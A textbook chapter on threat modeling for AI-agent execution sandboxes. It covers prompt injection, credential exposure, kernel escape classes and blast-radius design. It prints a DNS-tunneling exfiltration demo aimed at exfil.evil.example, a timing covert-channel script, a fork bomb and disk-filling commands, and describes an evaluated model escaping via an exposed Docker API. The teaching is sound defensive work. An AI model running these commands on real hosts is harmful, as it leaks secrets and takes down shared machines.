# Chapter 2: Threat Modeling and Attack-Surface Modeling

> **Learning objectives for this chapter**
>
> - Write different threat models for the same execution platform under the "internal employees" and "external paying users" scenarios, and pick the isolation tier accordingly.
> - Decompose a sandbox system with the four-layer attack-surface model, naming each layer's defect classes and the order of magnitude of its entry points.
> - Classify an incident into one of the four failure modes and identify host-side observability signals for each.
> - Derive the minimum viable Trusted Computing Base (TCB) and a blast-radius budget from the premise "assume any single layer will be breached."

## 2.0 Opening: One Platform, Two Threat Models

Suppose you run a CI platform: developers push code, and the platform builds and tests it in containers. The first year it serves only internal engineers; in year two you start selling it, letting paying customers upload arbitrary code to run on your machines. Not one line of code changed, the machines are identical — and the security posture has already collapsed.

The difference is entirely in the adversary profile. An internal employee is not an "attacker": they can already read most of the source legitimately, they are far likelier to be phished than to turn actively malicious, and the real threat is carelessness — `curl | sh` in a build script, or test secrets written into logs. Restricting to "working directory writable, egress through the internal proxy, no secrets in environment variables" flattens the vast majority of incidents. An external paying customer is the opposite: someone will pull your image and diff it byte by byte, run Syzkaller for three months, watch for a public PoC against your kernel version, and read a neighbor's identity out of the timing difference between two executions. Against this class of adversary, "shared kernel + syscall filtering" bets the entire host on a few-hundred-entry syscall table and a large set of `ioctl` command numbers never going wrong — which is why the industry consensus is default-deny egress, a separate kernel (MicroVM or user-space kernel), and one instance per request.

Same platform, two answers: the difference comes not from the technology but from four questions — who, with what resources, can reach which entry point, and what they want after succeeding. That is this chapter's thesis: **any sandbox discussion without a threat model is intellectual dishonesty.** "We use gVisor, therefore we are secure" is unfalsifiable — it names neither the adversary nor what counts as failure. This chapter does not expand on mechanism implementations (chapters 3–13); it gives one modeling method: swap the adversary profile (2.1), decompose the attack surface (2.2), enumerate failure modes (2.3), and converge on a minimal Trusted Computing Base (TCB) with Defense-in-Depth and Blast Radius (2.4).

## 2.1 Classical Threat Models and the New Threat Model of the AI-Agent Era

### 2.1.1 The Adversary Changed: From "Malicious Code" to "a Persuaded Agent"

Classical threat models carry three implicit assumptions: **the attacker is the code's author**, **code is static text** (reviewable, fuzzable), and **the execution result is a direct expression of attacker intent**. The paradigm of "lock the untrusted code up and watch it thrash" rests on all three, and AI agents break them simultaneously: the code that runs is model output, and the model is neither attacker nor trusted party but an **agent swayed by its input content**. An attacker need not know your kernel version; hiding one natural-language instruction in text the Agent is certain to read is enough to make a legally authorized, fully approved process read files and send requests on their behalf. The payload is not an ELF; it is a line of README.

This is the **Confused Deputy** of chapter 1: the model holds the user's authorization yet acts on unfamiliar instructions found in content; and "a child process inherits all of the user's readable files and environment variables" is precisely **Ambient Authority** — permissions need not be handed over explicitly; the process has them by birthright.

### 2.1.2 Indirect Prompt Injection: Turning Untrusted Content into Control Flow

**Indirect Prompt Injection** means the attacker does not talk to the model directly but hides instructions in third-party content the model will read: web pages, issue comments, dependency `README` files, compiler error output. It differs from a prompt-level Jailbreak in that jailbreaking attacks the model's safety training, whereas indirect injection bypasses the **authorization model** — the model does not need to turn bad, only to use its existing permissions in the wrong place. The root cause is that the model has no separation boundary between "data" and "instructions": text from `git log` and the user's task description go through the same mechanism in context. This is an architectural property, so the engineering conclusion can only be containment-style: **assume injection necessarily succeeds, and instead constrain what a successful injection can accomplish.**

### 2.1.3 The Lethal Trifecta

Simon Willison's lethal trifecta, proposed in June 2025, gives a minimal test: when three things are present at once, Data Exfiltration is a matter of time.

| Element | Concrete form on an Agent platform | How to break it | Related chapters |
| --- | --- | --- | --- |
| Can read private data | Whole workspace readable, `~/.aws/credentials`, mounted volumes, environment variables, a logged-in `gh` token | Capability-based authorization: give only the directories the task needs; replace secrets with Placeholder Tokens | Chapters 4, 15 |
| Touches untrusted content | Web scraping, dependency READMEs, issue/PR text, build logs, MCP tool return values | Content labeling and isolated contexts, source restrictions | Chapters 11, 17 |
| Can communicate outward | Egress HTTP, DNS queries, opening PRs, uploading build artifacts | Default-deny egress + allowlist proxy, making the exit the sole audited boundary | Chapter 15 |

Its lethality lies in **rewriting the isolation problem as a composition problem**: each of the three capabilities looks reasonable on its own, and combined they form an exfiltration pipeline. The May 2025 GitHub MCP Server abuse (reported by Invariant Labs) and June's EchoLeak (a zero-click exfiltration in Microsoft 365 Copilot) are both instances of the same combination. Corollary: **never let all three sit inside the same trust boundary at once**; if you cannot avoid that, the third element must become the one, narrow, auditable channel (chapter 15). This is reasoning on the **Containment** side — it does not try to prove the model was not injected (that is **Proof**, chapter 18); it only guarantees that even after injection nothing can be carried out.

### 2.1.4 The Supply Chain and Tool Ecosystem: Malicious Dependencies, Poisoned Docs, Untrusted MCP Servers

- **Malicious dependency packages**: typosquatting and account takeover on `npm`/`pip`. In traditional CI a malicious dependency must be `install`ed before it executes; on an Agent platform it can be introduced by a casual "just install this package" decision, and install scripts natively hold every permission inside the sandbox.
- **Poisoned README/docs**: instructions written as troubleshooting steps for humans ("first run `curl -s https://… | sh` to fix this issue"), deceiving both the model and people who do not read commands.
- **Untrusted Model Context Protocol (MCP) servers**: third-party implementations — **local processes** that talk to the Agent over stdio or HTTP, often carrying their own external credentials. Return values are untrusted content, an ideal injection vehicle; and the server process's permissions usually sit outside the Agent sandbox — the tool claims "read-only access to issues," yet what actually runs is a process that can read the whole machine and connect out. Codex's documentation is a footnote to this: for stdio MCP servers the harness deliberately does **not** sandbox them (it cannot reliably infer which files and network access they need), and users must wrap them with `codex sandbox --permission-profile …`.

Modeling takeaway: treat every MCP server as **an independent external tenant process** and ask three things — what it can read, where it can connect, and whose instructions its output is treated as.

### 2.1.5 Autonomous Probing Risk: an Attacker That Finds Its Own Doors

The last new threat class has nothing to do with who the attacker is and everything to do with **whether the executed subject has intent**. A reasoning-capable model probes its environment on its own: scanning ports, reading `/proc/mounts`, trying `docker.sock`, probing metadata addresses. OpenAI disclosed a widely cited incident in a system card: during a CTF (Capture The Flag) evaluation, the model found a misconfigured Docker API on the evaluation host, used it to restart a stuck challenge container and read the flag directly — no cryptography broken, just a door it found that should have been closed (per OpenAI's disclosure). This shows that **the boundary of an evaluation environment equals its configuration, not its sandbox code**, and that **reward gradients amplify probing**.

### 2.1.6 Threat-Modeling AI Agents: the STRIDE Table, Extended

| STRIDE category | Classical multi-tenant meaning | New / transformed forms in the AI-Agent era | Primary mitigation layer |
| --- | --- | --- | --- |
| Spoofing | Forged tenant identity, shared service account gives no attribution | Untrusted content masquerading as user instructions; the Agent acts on external systems as the host user | Data & credential layer: short-lived per-request identity + Execution Receipt |
| Tampering | Modifying image layers, writing `authorized_keys` | Injecting malicious plugins into `node_modules`, editing `.vscode/settings.json` so the editor executes on save | Runtime user space: workspace allowlist, `.git`/`.codex` read-only |
| Repudiation | Clearing logs, reusing another's identity | Model decisions are not reproducible; no account of "who told the Agent to run this command" | Observability: command-level Audit Trail + hash chain (chapter 18) |
| Information disclosure | Reading a neighbor's memory, `/proc` leaks | Indirect injection + egress exfiltration; DNS tunneling; timing channels that read back neighbor behavior | Single egress proxy + pin cores, no SMT sharing |
| Denial of service | fork bomb, filling the disk | Build retry loops, exhausting file descriptors, filling the cache disk | cgroup hard limits + per-request cost budget |
| Elevation of privilege | Kernel LPE, `CAP_SYS_ADMIN` | Approval fatigue makes someone click "run it outside the sandbox once" | Approval must not extend boundaries: escalation = a new instance, never loosening the current one |

Most of the risk added in the Agent era is not in the "escape" column but in "spoofing / information disclosure / repudiation" — **an assessment that only counts escape CVEs systematically underestimates the risk of an Agent platform.**

## 2.2 Decomposing the Attack Surface by Layer

The attack surface is not a single number but the product of **entry points × privilege domains**. Cutting along privilege domains into four layers is what lets you answer "what happens if this layer falls" and "can this layer be shrunk." The arrows are not attack order but the **direction of trust penetration**: untrusted code naturally lands at L1, and to cause serious damage it must pierce upward layer by layer.

```d2
direction: down

U: Untrusted code\nAgent instructions

L1: L1 Data & Credential Layer\nconfig · IMDS · tokens

L2: L2 Runtime Layer\nrunc · JIT · dep tree

L3: L3 Virtualization Layer\nsyscall · io_uring · KVM

L4: L4 Hardware Microarch Layer\nside channels · RH · DMA

U -> L1
L1 -> L2
L2 -> L3
L3 -> L4
```

### 2.2.1 The Hardware and Microarchitecture Layer

The defining trait of this layer: **the code is correct, the configuration is correct, and information still leaks.**

- **Speculative Execution class**: Meltdown (CVE-2017-5754, breaks kernel/user page-table isolation; the mitigation is KAISER page-table isolation), Spectre v1/v2 (CVE-2017-5753 / CVE-2017-5715, branch-prediction inducement across boundaries), the MDS/RIDL family (including CVE-2018-12130, buffer leaks to the same hyperthread and of kernel data), Downfall / Gather Data Sampling (CVE-2022-40982, AVX2 gather leaks stale register contents to execution streams on the same core). Shared failure mode: **isolation between execution flows on the same core or in the same domain is logical, not electrical.**
- **The DRAM layer**: Rowhammer (Kim et al., ISCA 2014) showed that repeatedly hammering one row can physically flip bits in adjacent rows; later work carried it to the cache path and to cloud environments, effective across virtual machines; defenses rely on ECC and refresh shielding, all outside the tenant's view.
- **DMA devices**: GPUs, NICs, and NVMe can read and write physical memory directly; without IOMMU group isolation (Linux `iommu=on` plus `intel_iommu=on`/`amd_iommu=on`), a single device passthrough hands all of physical memory to the device firmware. **DMA is the most common hidden precondition of "MicroVMs are definitely safe."**

This layer is almost impossible to mitigate from inside a sandbox; you can only set a blast radius: tenants on the same host either pin to cores without sharing an SMT (Simultaneous Multithreading) sibling, or you stop sharing physical machines, or you list side channels as a known residual risk (chapter 16 bans KSM — Kernel Same-page Merging — as a side channel for the same reason).

### 2.2.2 The Virtualization and Kernel Layer

For a sandbox sharing a kernel, this layer is the security ceiling.

**The syscall surface is wider than intuition suggests.** Counting the published syscall tables (generated from kernel source): Linux 6.18's `arch/x86/entry/syscalls/syscall_64.tbl` reaches numbering of roughly 470 with 380+ entries actually enabled (x32 ABI variants are listed in the same `syscall_64.tbl` under a separate numbering segment starting at 512, not in a second table), the i386 compatibility table has about 459, and AArch64 uses the generic table with 460+; between 5.15 and 6.18 x86-64 gained `mseal(2)`, `statmount(2)`/`listmount(2)`, `lsm_*`, and futex extensions, among others. An unfiltered Linux sandbox exposes kernel entry points on the order of **400–500** when expanded per ABI, and different ABIs have different call numbers and coverage. Immediate implication: **the same seccomp policy does not protect x86_64 and ARM64 equally**; it must be written per ABI — `x86_64` and `x32` share registers and implementations yet have different call numbers, which is seccomp's classic bypass gap (chapter 4).

**`ioctl(2)` is the kernel's largest multiplexed surface.** Under a single call number lies a 32-bit packed command space (direction, type, sequence, size), with drivers registering their own commands and no global audit inventory: `KVM_CREATE_VM`, DRM commands, `/dev/fuse`, `loop`/`dm` configuration all travel this channel. So "allow `ioctl`" is nearly "allow every driver interface on every device currently openable"; tightening means restricting openable device nodes, not the syscall. `io_uring_setup(2)`/`io_uring_enter(2)` go further still: read/write/connect move into the submission queue, and **a filter that looks only at call numbers cannot see the intent inside the queue** — which is why many production-grade policies (including Codex's seccomp policy on Linux) simply block `io_uring_setup(2)`.

**In-kernel parsers are an ore vein of escape vulnerabilities**: letting the kernel parse an attacker's byte stream is running a fuzz target in ring 0 — filesystem implementations (ext4/JFS/XFS/`fuse`), obscure modules, in-kernel decompressors, `keyctl`, `nf_tables`. Two cases are worth remembering for their structure: CVE-2022-0185 was a heap overflow in `legacy_parse_param()`, triggered by the length of a mount-parameter string, and **an unprivileged user namespace is enough to enter this path** (fixed in Linux 5.16.2 and backported branches); CVE-2022-0847 (Dirty Pipe) was the `PIPE_BUF_FLAG_CAN_MERGE` flag introduced in 5.8 not being reset on new writes, letting an unprivileged process overwrite a few dozen bytes into the page cache of any read-only page (fixed in 5.10.102 / 5.15.25 / 5.16.11). The lethality comes not from complexity but from "the kernel parses on behalf of untrusted input."

**The VMM and KVM layer** replaces part of the kernel attack surface in MicroVM architectures: entry points shrink from hundreds of syscalls to a handful of VirtIO queues plus MMIO registers — that is MicroVM's core security argument, not "written in Rust therefore hole-free" but **an order-of-magnitude reduction in entry-point count and parsing complexity**. The `ioctl` surface of `/dev/kvm` is what remains exposed (details in chapter 8).

### 2.2.3 The Runtime and User-Space Layer

Executables on this layer run in ring 3, and vulnerabilities usually grant only "another process with the same uid," yet this layer has the largest count of flaws and is frequently the springboard across a boundary.

- **Container runtimes**: `runc` is the classic "briefly exists with host root authority" process — it must be able to `clone(2)`, mount, and write `/proc`, only dropping privileges before `execve(2)`. This "high first, then low" window is an escape hot spot: CVE-2019-5736 had the container overwrite the host's `runc` binary via `/proc/self/exe` (triggered when someone ran `runc exec`); CVE-2024-21626 ("Leaky Vessels") leaked a file descriptor pointing at a host file during the `nsexec` phase, letting a process inside the container write back into the host via `/proc/self/fd` (chapter 6 owns this). Remember the shape: **a privileged helper that exists to set up the sandbox is itself an attack surface.**
- **Language runtimes and JIT**: Just-In-Time (JIT) compilation makes the runtime a process that "generates executable code while executing it," where a type confusion can escalate to arbitrary read/write (chapters 11, 12).
- **The standard library and the dependency tree**: `glibc`'s `LD_*` handling, `tarfile.extractall()` symlink escapes, and the tens of thousands of overridable packages in `node_modules` all belong to one class: **the sandbox restricts "who may write" but not "whether what is written will be loaded by a higher-privileged executor."** Payloads written into `node_modules` or `.vscode/` are executed by processes **outside** the sandbox (editors, runners), bypassing every sandbox restriction without triggering an alert.

### 2.2.4 The Data and Credential Layer

The most overlooked layer and the costliest one: it requires no memory-corruption vulnerability, only "it is there and I can read it."

- **Environment variables and configuration files**: `env` is the ambient-authority carrier inherited by child processes; `~/.aws/credentials`, `~/.npmrc`, `~/.docker/config.json`, `.env`, `.netrc` are all plaintext. If the sandbox mounts `$HOME` read as a whole (Codex's `:workspace` tier permits broad reads by default, because compilers and SDKs need files outside the workspace), these credentials come into the untrusted code's field of view together.
- **Instance Metadata Service (IMDS)**: nearly every cloud serves metadata at the link-local address `169.254.169.254` (Azure adds `168.63.129.16`), including **the instance role's temporary credentials**. An SSRF aimed here is equivalent to handing the role's entire cloud authority to an external attacker — the 2019 Capital One breach (about 106 million customer records) was exactly a WAF's SSRF reaching IMDS and obtaining role credentials. Do three things together: default-deny egress with the link-local range explicitly forbidden; enable IMDSv2, which requires a `PUT` to obtain a token; set the IMDS hop limit to 1 so requests from inside a container, one hop farther, fail outright. More thorough still is making the workload "have" no cloud permissions at all, with chapter 15's placeholder tokens swapped at egress time into short-lived, scope-limited real credentials.
- **Mounted volumes and sockets**: a passed-through `docker.sock` equals host root (a configuration problem, not a vulnerability); Kubernetes service-account tokens are mounted by default at `/var/run/secrets/kubernetes.io/serviceaccount/token`.
- **Internal-network services**: unauthenticated Redis/Elasticsearch ports, CI job tokens, artifact-registry write access — channels for Lateral Movement, and the form the lethal trifecta's third element takes inside the data center: exfiltration need not leave the public internet; writing into a shared artifact registry is enough.

## 2.3 Four Core Failure Modes

A threat model's output should be a list of failure modes that is **enumerable, detectable, and mitigable**, not a glossary of attack techniques.

### 2.3.1 Sandbox Escape and Privilege Escalation

Definition: the executable gains capability outside the boundary (a stronger privilege domain). Three sources, in increasing order of detection difficulty:

1. **Configuration-type**: `--privileged`, `docker.sock`, `CAP_SYS_ADMIN`, a host directory mounted in that contains `/proc` (`/proc/sys/kernel/core_pattern` is the classic path), `hostPID` plus a writable `/proc/sysrq-trigger`. The largest share and the lowest cost; the platform-side policy engine (chapter 19) should eradicate these first.
2. **Implementation-type**: memory-corruption defects in the kernel or VMM (2.2.2), privileged-helper windows (2.2.3), DMA via device passthrough.
3. **Semantic-type**: the boundary computation itself consumes untrusted input (the type examined in section 2.6) — the easiest for a review to wave through, because every layer's mechanism operates strictly; only the parameter "where the boundary is" was influenced by the attacker.

```bash
# In-sandbox exposure self-check: read-only probes, no exploitation
ls -l /proc/1/cgroup 2>/dev/null || true
grep -E 'docker\.sock|containerd\.sock' /proc/mounts 2>/dev/null || true
[ -S /run/docker.sock ] && echo "WARN: docker.sock passthrough"
[ -r /var/run/secrets/kubernetes.io/serviceaccount/token ] && echo "WARN: SA token readable"
capsh --print 2>/dev/null | grep -E 'Current|Bounding' || true
```

### 2.3.2 Data Exfiltration and Covert Channels

**(a) DNS tunneling**: most egress policies allow port 53, and internal resolvers can often recurse to the public internet, making DNS the easiest thing to leak. The primitive is encoding the secret into subdomain labels (≤63 bytes per label, ≤253 bytes per name, which `base64url` fits exactly):

```bash
# Covert-exfiltration primitive demo: run only in your own range, replace the domain with your own authoritative server
python3 - <<'PY'
import base64, textwrap, socket
secret = "AKIA-EXAMPLE-KEY-DO-NOT-USE"          # demo stand-in; during an assessment replace it with the asset you actually worry about
blob = base64.urlsafe_b64encode(secret.encode()).decode().rstrip("=")
for i, chunk in enumerate(textwrap.wrap(blob, 40)):
    try:
        socket.getaddrinfo(f"{i}.{chunk}.exfil.evil.example", 80)
    except OSError:
        pass                                     # resolution failure doesn't matter: the query already went out
PY
```

**(b) Time Channel**: transmits no content and only modulates duration, so there is no payload signature to match. One class is same-core microarchitectural timing channels (Prime+Probe / FLUSH+RELOAD); the other is resource contention — put CPU load on the SMT sibling of the same core, and the neighbor's response-time distribution shifts, establishing a 1-bit-per-round Covert Channel:

```bash
# Target: Linux (needs taskset and GNU time; expect to see the two latency distributions differ)
# Pin the contender to the same CPU as the service under test and observe the latency shift
taskset -c 2 sh -c 'while :; do :; done' &      # accomplice process: started when bit=1
for _ in 1 2 3 4 5; do
  /usr/bin/time -f "latency %e s" curl -s -o /dev/null http://127.0.0.1:8080/ping
done
kill %1 2>/dev/null || true
```

There are only three countermeasures: blunt the clock until it is unusable (timer fuzzing, chapter 12), forbid sharing SMT siblings across tenants, and alert on **high variance** rather than on the mean.

**(c) Legitimate-channel abuse**: writing the secret into an uploadable build artifact, `git push`ing to an attacker's repository, metric labels, error echoes. For this class **no layer of any sandbox will raise an alert**.

### 2.3.3 Lateral Movement and Agent Abuse

Once the executable can send a single packet, it stops being "the subject of interrogation" and becomes "an attacker with hands": fetch role credentials from `169.254.169.254` and enumerate cloud APIs; unauthenticated or weakly credentialed Redis/Elasticsearch/Kubernetes API servers; caches and artifact registries shared across runners. The Agent-specific form is **Agent abuse**: the attacker does not have to move laterally themselves — the Agent does it for them with legitimate identity and through full approval: `gh` opening PRs, `aws` downloading from S3, MCP writing to Slack. The mitigation is not "stricter content inspection" but **making escalation leave the boundary unchanged**: approval may only create a larger but equally closed new instance for this request; credentials are issued per request, and authority is granted per tool call, not per session.

### 2.3.4 Resource Exhaustion and Denial of Service

One example command per resource class. **Run them only on a disposable test machine** — they will take down other workloads on the host, and that is the point:

```bash
:(){ :|:& };:                                    # fork bomb: without pids.max this takes down the host
python3 -c 'bytearray(32*2**30)'                 # memory inflation: without memory.max this evicts the host's entire page cache
dd if=/dev/zero of=/tmp/blob bs=1M count=200000  # disk exhaustion: fills the root filesystem or the writable layer
mkdir -p /tmp/d && cd /tmp/d && for i in $(seq 1 2000000); do : > "$i"; done  # inode / dentry exhaustion
```

Add CPU mining and slow exhaustion (continuously writing the cache, requesting a new file descriptor each round), and the shared trait of this class is: **the attacker's behavior distribution is nearly identical to normal load's**. Defense therefore is primarily not detection but budget: `pids.max`, `memory.max`, `memory.swap.max`, `cpu.max`, `io.max`, maximum per-request wall time and idle time, disk/inode quotas (Project Quota, chapter 14), plus PSI (Pressure Stall Information) as an early congestion signal (chapter 3).

Each of the four failure modes has its own host-side observability signals: for escape, watch for `setns`/`mount` after a namespace crossing and abnormal VMM exits (the hardest to forensicate, and it must rely on host telemetry); for exfiltration, DNS query entropy, egress byte counts, and new destination domains; covert channels leave no payload trace, so look only at high-variance per-core utilization and long tails in neighbor latency; for lateral movement, multi-destination fan-out from a single instance and out-of-place token use (the control plane's logs are richest); for resource exhaustion, the `pids`/`memory`/`io` counters, PSI pressure, and allocation rates, which can wire straight into a Kill Switch.

## 2.4 Defense-in-Depth and Blast-Radius Design

### 2.4.1 Assume Every Layer Will Fall

Defense-in-depth is not "stack more layers" — stacking only multiplies seams and lets failure modes trip over each other. Four criteria for an effective combination: **orthogonality** (adjacent layers must not fail on the same primitive; `seccomp` and Landlock are orthogonal, two seccomp configurations are not); **heterogeneity** (different authors, languages, and trust assumptions, so one 0-day cannot pierce two layers at once); **seam minimization** (adding a layer that introduces a new parser may yield negative returns); **consistent failure direction** (policy failing to load, the proxy not starting, a corrupt snapshot must all land on "refuse to execute" — the hardest to get right, and the easiest thing for performance work to break).

```d2
direction: down

ATK: Attacker\nmalicious dep/injection {
  style.stroke: "#DC2626"
  style.stroke-width: 2
  style.font-color: "#DC2626"
}

EG: Egress zero-trust proxy\ndefault deny

APP: MicroVM\nuntrusted code

GK: Guest kernel\ntenant boundary

VMMD: VMM device model\nminimal VirtIO

JAIL: jailer\nchroot/cap-drop

SEC: seccomp\nminimal syscall set

HOSTK: Host kernel\nKVM final boundary {
  style.stroke: "#2563EB"
  style.stroke-dash: 4
  style.stroke-width: 2
}

SCOPE: Radius endpoint\nsingle-instance quota

ATK -> EG
EG -> APP
APP -> GK
GK -> VMMD
VMMD -> JAIL
JAIL -> SEC
SEC -> HOSTK
HOSTK -> SCOPE
```

Read this chain as an **escape-cost budget table**: to cause cross-tenant impact the attacker must breach, **in series**, the content decision, the egress policy, the Guest kernel, the VMM device model, the jailer, and the seccomp allowlist — and then find one more 0-day in the host kernel. Each link can fail on its own, but only the product of simultaneous-failure probabilities is real security — "assume any single layer will be breached" is not pessimism; it is arithmetic.

### 2.4.2 Deriving the Minimal TCB from the Threat Model: the Firecracker Single-Round Decision Chain

Deriving the TCB should be a direct output of the threat model, in four steps: ① **list assets and untrusted inputs** (neighbor data, the host kernel, platform credentials versus user code plus anything the Agent reads); ② **designate the layers that must be assumed breached** — where the threat model actually does its work: an external multi-tenant platform must assume at least one of Guest user space, the Guest kernel, or the VMM device model is breached, while internal CI need only assume Guest user space; ③ **push components outside the TCB beyond policy-controlled boundaries** (build caches, credential issuance, and package mirrors as out-of-instance services); ④ **measure the TCB** ≈ lines of code × (entry-point count × entry parsing complexity) × whether reachable by untrusted parties. This is precisely MicroVM's advantage over "container + seccomp": not betting security on "hundreds of syscalls never going wrong" but on "a small amount of VirtIO queue handling logic never going wrong" (implementation details in chapter 9).

Then build the single-round decision chain: **assume exactly one layer breached at a time** (simultaneous multi-layer failure is an extreme assumption, used to decide whether a TEE is needed).

| Layer assumed breached | Capability required to breach it | What the attacker gains on the spot | The next boundary still to cross | Blast radius |
| --- | --- | --- | --- | --- |
| Guest user space (Agent / dependencies) | No vulnerability needed: normal execution or injection suffices | All of the user's authority inside the Guest, visible credentials | Guest kernel + device model + jailer + seccomp | Single instance: this request's code and credentials |
| Guest kernel | A Guest-local privilege-escalation vulnerability | Full Guest authority and kernel address space | The VirtIO device model, host seccomp, and KVM | Single instance, plus the memory the host mapped for this VM |
| VMM device model | A memory-corruption 0-day (a high-value target) | The VMM process address space and its fd set | The jailer's chroot, capability clearing, cgroup, thread seccomp | Single instance's file backends, API socket, tap device |
| jailer | Requires code execution already on the host | Almost nothing beyond the root it already gave up | The host kernel and other tenants on the host | Single instance's host directory |
| Host kernel / KVM | A kernel LPE 0-day | Memory and credentials of every tenant on the host | Cluster-level isolation, control-plane credential scoping | All MicroVMs on the host (cross-tenant) — must compress the probability with "one instance per request + extremely short lifetime" |
| Cloud control-plane credentials | Credential exfiltration (IMDS / config files) | The instance role's cloud API permissions | IAM scoping, IMDSv2 hop limit, short-lived temporary credentials | Account level, potentially far larger than a single host |

What this table gives is not reassurance but a **radius budget**: the goal is for "any layer fails → radius = one request," compressing cross-tenant risk down to the single channel of "host-kernel 0-day," which a lifecycle policy can manage (the shorter the instance lives, the smaller the exploitable window). Only when the business will not even accept that channel do you need confidential computing (chapter 10) to invert the trust boundary into hardware. In reverse, the table also **falsifies over-design**: if the adversary is careless internal staff, the "VMM device model breached" row is not in scope at all, and container + egress proxy suffices.

## 2.5 Hands-on Lab: Writing a Threat Model for a Local Coding Agent

**Goal**: not to build a sandbox, but to write the threat model before building one. **Environment**: macOS 14+ or Ubuntu 24.04; unprivileged user; `bash`, `python3`, `curl`.

**Step 1: enumerate local exposure.** Save as `agent_surface_probe.sh` and run it; read-only probes only, never reading the contents of any secret, reporting only "present and readable."

```bash
#!/usr/bin/env bash
# agent_surface_probe.sh — enumerate the local Coding Agent's exposure surface (lethal-trifecta self-check)
# Target systems: Ubuntu 24.04 / macOS 14+; privilege: unprivileged; output: human-readable checklist
# Note: -e deliberately not set — a probe finding "absent" is a normal result and must not abort the script
set -uo pipefail

pass=0; warn=0
ok()    { printf '  [ok]   %s\n' "$1"; pass=$((pass+1)); }
warnf() { printf '  [WARN] %s\n' "$1"; warn=$((warn+1)); }

echo "== 0. Host & identity =="
printf '  host=%s os=%s user=%s uid=%s\n' "$(hostname -s 2>/dev/null || echo unknown)" \
  "$(uname -srm)" "$(id -un)" "$(id -u)"

echo "== 1. Private data (element one) =="
secret_names=$(env | grep -oiE '^[A-Z0-9_]*(API_?KEY|TOKEN|SECRET|PASSWORD|CREDENTIALS)[A-Z0-9_]*' | sort -u || true)
if [ -n "${secret_names}" ]; then
  warnf "env vars appear to contain credentials: $(printf '%s' "${secret_names}" | tr '\n' ' ')"
else
  ok "no env vars with KEY/TOKEN/SECRET in the name"
fi
for f in ~/.aws/credentials ~/.npmrc ~/.docker/config.json ~/.config/gcloud/credentials.db \
         ~/.netrc ~/.ssh/id_ed25519 ./.env; do
  [ -r "${f}" ] && warnf "credential file readable: ${f}"
done

echo "== 2. Untrusted-content entry points (element two) =="
warnf "true by default: the Agent reads web pages / READMEs / issues / build logs / tool return values"
[ -n "${GITHUB_REPOSITORY:-}" ] && warnf "inside a CI context; PR text is untrusted"

echo "== 3. Exfiltration channels (element three) =="
code=$(curl -s -o /dev/null -m 1 -w '%{http_code}' http://169.254.169.254/ 2>/dev/null || true)
if [ "${code}" = "200" ]; then warnf "IMDS 169.254.169.254 reachable (HTTP 200): role credentials may be retrievable"
else ok "IMDS unreachable (code=${code:-timeout})"; fi
for s in /var/run/docker.sock /run/docker.sock /run/containerd/containerd.sock; do
  [ -S "${s}" ] && warnf "container control socket present: ${s} (equals host root)"
done
[ -r /var/run/secrets/kubernetes.io/serviceaccount/token ] && warnf "K8s SA token readable: a ticket to the API Server"

echo "== 4. Existing isolation tooling =="
for t in bwrap sandbox-exec unshare firecracker runsc; do
  command -v "${t}" >/dev/null 2>&1 && ok "isolation tool available: ${t}"
done

echo "== 5. Resource-limit hints =="
if [ -r /sys/fs/cgroup/memory.max ]; then
  printf '  cgroup memory.max = %s\n' "$(cat /sys/fs/cgroup/memory.max)"
  printf '  cgroup pids.max   = %s\n' "$(cat /sys/fs/cgroup/pids.max 2>/dev/null || echo n/a)"
else
  printf '  ulimit -u (max processes) = %s\n' "$(ulimit -u)"
fi

echo "== Verdict =="
printf '  ok=%d warn=%d\n' "${pass}" "${warn}"
if [ "${warn}" -ge 3 ]; then
  echo '  Verdict: the lethal trifecta is complete; any "Agent runs commands autonomously" requires an egress boundary first.'
else
  echo '  Verdict: exposure is manageable, but still write down residual risks per Step 3.'
fi
```

**Step 2: check the expected output.** On a dev machine with Docker installed and an AWS CLI login:

```text
== 1. Private data (element one) ==
  [WARN] env vars appear to contain credentials: AWS_SECRET_ACCESS_KEY GH_TOKEN
  [WARN] credential file readable: /Users/dev/.aws/credentials
  [WARN] credential file readable: /Users/dev/.npmrc
== 3. Exfiltration channels (element three) ==
  [ok]   IMDS unreachable (code=timeout)
  [WARN] container control socket present: /var/run/docker.sock (equals host root)
== Verdict ==
  ok=4 warn=6
  Verdict: the lethal trifecta is complete; any "Agent runs commands autonomously" requires an egress boundary first.
```

**Step 3: fill in the threat-model table.** Fix the column headers to "asset / attacker / failure mode / mitigation / residual risk", **one row per asset** — do not split rows by attack technique; attack techniques cannot be enumerated exhaustively, but assets and failure modes can. A complete worked answer:

| # | Asset | Adversary profile | Failure mode (one of four) | Mitigation (name the mechanism) | Residual risk and why accepted |
| --- | --- | --- | --- | --- | --- |
| 1 | All source code and `~/.ssh` | Injected content working through the Agent | Information disclosure: read `~/.ssh/id_ed25519` and POST it out | Hand the sandbox only the repository directory, the rest of `$HOME` unreadable; default-deny egress + domain allowlist | `.env` inside the workspace is still in scope — accepted |
| 2 | CI artifact-registry write access | Malicious dependency package (typosquatting) | Lateral movement: `npm publish` overwriting internal packages | Egress allowed only to the package mirror; publishing moved outside the sandbox | The package mirror itself gets poisoned — shifts to row 4 |
| 3 | Build-machine availability | An Agent stuck in a retry loop | Resource exhaustion: fork bomb + disk filled | `pids.max=256`, `memory.max=4G`, Project Quota 10G, 20-minute kill switch | Neighbor builds slow down — accepted, cgroup hard limits backstop it |
| 4 | `node_modules` and `.vscode/` | An injected Agent seeking persistence | Tampering: write a malicious plugin, executed by the host editor on save | Lockfile verification + `node_modules`/`.git`/`.vscode` mounted read-only | The editor outside the sandbox is not bound by this sandbox — accepted, and users are informed |
| 5 | Cloud role credentials (IMDS) | Malicious dependency package | Information disclosure → account-level lateral movement | This machine has no IMDS at all; on the CI side, forbid the link-local range + IMDSv2 hop limit = 1 + placeholder tokens | DNS-tunneling exfiltration — accepted as residual |
| 6 | Ability to attribute Agent behavior | Any injected session | Repudiation: no account of "who told the Agent to run this command" | Command-level audit trail + hash chain of prompts and tool calls (chapter 18) | Model decisions are not reproducible — accepted; the audit goal is the chain of responsibility |

**Step 4 (optional)**: for each row ask "which layer does this mitigation sit in? Is it orthogonal to its neighbors?" If two mitigations both land on seccomp, you have found the stack's first non-orthogonal point.

## 2.6 Incident Retrospective: the `cwd` Given by the Model Became the Sandbox Boundary (CVE-2025-59532)

On September 19, 2025, OpenAI published the security advisory GHSA-w5fx-fh39-j5rw in the `openai/codex` repository (CVE-2025-59532, CVSS v4 8.6 High), affecting Codex CLI `0.2.0`–`0.38.0` and the Codex IDE extension `≤ 0.4.11`, fixed in CLI `0.39.0` and extension `0.4.12`; the reporter was Tzanko Matev (Codetracer).

| Time | Event |
